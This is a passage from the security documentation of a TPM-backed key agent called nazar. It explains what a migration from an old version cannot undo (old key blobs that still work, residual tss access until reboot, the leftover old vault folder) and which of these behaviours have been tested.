  every user service and `systemd-run --user` program it starts later gets `tss` too. Until the
  reboot a program of yours can still use the TPM. Install does not claim otherwise, and it kills
  nothing.
- The migrated keys are the old keys: the vault is copied, so the blobs are the same. A program
  that copied `~/.nazar/vault` before the migration and still reaches the TPM loads them and
  signs with the keys nazar uses now, with no rule, no prompt and no log line. So reboot after a
  migration, and delete the old folder (below).

What it cannot undo:

- **A secret stored under the old agent may have been read**, with no trace. Rotate the ones that
  matter.
- **A copy of an old key blob still works** for anyone who reaches the TPM: before the reboot any
  program of yours that kept `tss`, after it root, a member of `tss`, or whoever holds the machine
  (7.17). The migrated keys are those blobs. Make new keys for what matters and delete the old
  ones.
- **The two bytes of a key's record come as they were** (7.3). A program could have cleared
  `--always-ask` or `--only-when-unlocked` on a key before the migration. `nazar ssh-key list`
  shows what each key has now.
- **The old folder stays**, as `~/.nazar.v1` once you have run `nazar install`. It still holds the
  old vault, which your programs can read. Delete it when the new setup works.

Verified in portable tests through seams, never on a machine: the refusal of links, of files that
are not yours and of other names, the dropped approval, and that nobody is added to `tss`
(`cmd/nazar/migratelinux_test.go`, `installsystem_test.go`). Not run: a migration of a real 0.1.6 install (docs/RELEASING.md,
step 5).
